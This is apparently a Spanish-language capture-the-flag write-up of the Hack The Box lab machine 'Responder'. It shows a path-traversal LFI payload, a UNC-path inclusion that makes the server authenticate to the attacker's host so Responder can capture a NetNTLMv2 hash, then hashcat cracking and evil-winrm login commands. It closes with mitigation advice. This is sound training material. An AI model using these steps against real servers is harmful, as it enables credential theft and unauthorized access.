---
description: >-
  Windows con XAMPP. LFI en index.php, inclusión de una ruta UNC para capturar
  el hash NetNTLMv2 con Responder, crackeo con hashcat y acceso por WinRM.
icon: windows
cover: ../../.gitbook/assets/cover-responder.jpg
coverY: 0
layout:
  cover:
    visible: true
    size: full
---

# Responder

`Windows` `LFI` `SMB` `NTLM` `Responder` `hashcat` `WinRM` `evil-winrm`

| Campo | Valor |
| ----- | ----- |
| Plataforma | Hack The Box, Starting Point Tier 1 |
| Dificultad | Muy fácil |
| Sistema operativo | Windows (XAMPP: Apache + PHP) |
| Fecha | 12 de diciembre de 2026 |
| Tiempo total | 40 minutos aproximadamente |

## Resumen

Servidor Windows con XAMPP. El parámetro `page` de `index.php` va directo a `include()` de PHP, lo que da LFI. Al apuntarlo a una ruta UNC de mi máquina, el servidor intentó autenticarse por SMB y Responder capturó el hash NetNTLMv2 de Administrator. Lo crackeé con hashcat y rockyou y entré por WinRM con evil-winrm como administrador.

***

## 1. Reconocimiento

Escaneo completo de puertos TCP:

{% code title="Kali" %}
```bash
sudo nmap -p- --open -sS --min-rate 5000 -n -Pn 10.129.5.191 -oN allPorts
```
{% endcode %}

Puertos abiertos (el resto, filtrados):

| Puerto | Servicio | Nota |
| ------ | -------- | ---- |
| 80/tcp | http | Apache + PHP |
| 5985/tcp | wsman | WinRM, administración remota de Windows |
| 7680/tcp | pando-pub | Probablemente Delivery Optimization de Windows Update. No lo usé |

La web responde con el nombre virtual `unika.htb`, así que lo agregué a `/etc/hosts`:

```bash
echo "10.129.5.191 unika.htb" | sudo tee -a /etc/hosts
```

## 2. Enumeración

**Web (80):** sitio estático "Unika" de diseño web, con Apache y PHP. Los errores muestran la ruta `C:\xampp\htdocs`, así que es XAMPP en Windows.

El selector de idioma carga las páginas así:

```
http://unika.htb/index.php?page=french.html
```

El parámetro `page` decide qué archivo incluye el servidor. Es la señal clásica de file inclusion.

Prueba de LFI con path traversal hacia un archivo que siempre existe en Windows:

```
http://unika.htb/?page=../../../../../../../../windows/system32/drivers/etc/hosts
```

Devolvió el archivo hosts de Windows. **LFI confirmada.**

**WinRM (5985):** abierto, pero todavía sin credenciales.

## 3. Acceso inicial

**Técnica:** inclusión de una ruta UNC para robar el hash NetNTLMv2.

{% hint style="info" %}
En Windows, `include()` de PHP acepta rutas UNC (`\\host\recurso`) aunque `allow_url_include` esté desactivado, porque las trata como archivos locales. Para abrirlas, Windows se autentica por SMB contra ese host con la cuenta que corre el servicio. Responder se queda con el desafío NTLM.
{% endhint %}

{% stepper %}
{% step %}
### Levantar Responder en la interfaz de la VPN

```bash
sudo responder -I tun0
```

Avisó que no podía usar los puertos 80 y 443 porque estaban ocupados. No importa, la captura es por SMB.
{% endstep %}

{% step %}
### Hacer que el servidor incluya un archivo de mi máquina

```
http://unika.htb/?page=//10.10.16.X/somefile
```

La página muestra un warning de `include()` con "Permission denied", y en Responder aparece el hash NTLMv2-SSP de `RESPONDER\Administrator`.
{% endstep %}

{% step %}
### Crackear el hash

Guardé la línea completa del hash en `ntlm.txt`:

```bash
hashcat -m 5600 ntlm.txt /usr/share/wordlists/rockyou.txt
```

La rompió en menos de un segundo. Estaba entre las primeras palabras de rockyou.
{% endstep %}

{% step %}
### Entrar por WinRM

```bash
evil-winrm -i 10.129.5.191 -u administrator -p '<PASSWORD>'
```

Shell de PowerShell como Administrator.
{% endstep %}
{% endstepper %}

## 4. Escalada de privilegios

No hizo falta escalar. La credencial crackeada es la del Administrador local, que ya tiene control total del equipo.

Búsqueda de la flag desde evil-winrm:

```powershell
cd C:\Users ; dir                 # Administrator, mike y Public
cd C:\Users\mike\Desktop ; dir    # flag.txt
type flag.txt
```

## 5. Flags

| Flag | Ubicación |
| ---- | --------- |
| user | `C:\Users\mike\Desktop\flag.txt` |
| root | No aplica. Starting Point tiene una sola flag |

{% hint style="danger" %}
No publico contraseñas, hashes ni valores de flags.
{% endhint %}

## 6. Lecciones aprendidas

* LFI en Windows: ruta de prueba `windows/system32/drivers/etc/hosts`.
* Una LFI en Windows puede terminar en robo de credenciales si se incluye una ruta UNC.
* Responder captura NetNTLMv2 y hashcat lo rompe con el modo `5600`.
* Con credenciales y el 5985 abierto, evil-winrm da shell directa.

## 7. Mitigación

* Validar el parámetro `page` contra una lista blanca de archivos permitidos en lugar de pasarlo directo a `include()`.
* Rechazar rutas con `../` y rutas UNC (`\\` o `//`), y limitar PHP con `open_basedir` a la carpeta de la web.
* Bloquear el tráfico SMB saliente (445 y 139/TCP). Un servidor web no necesita conectarse por SMB hacia afuera.
* No correr Apache con la cuenta Administrator y usar una contraseña fuerte y única.
* Restringir WinRM a la red de administración, o usarlo solo por HTTPS (5986).
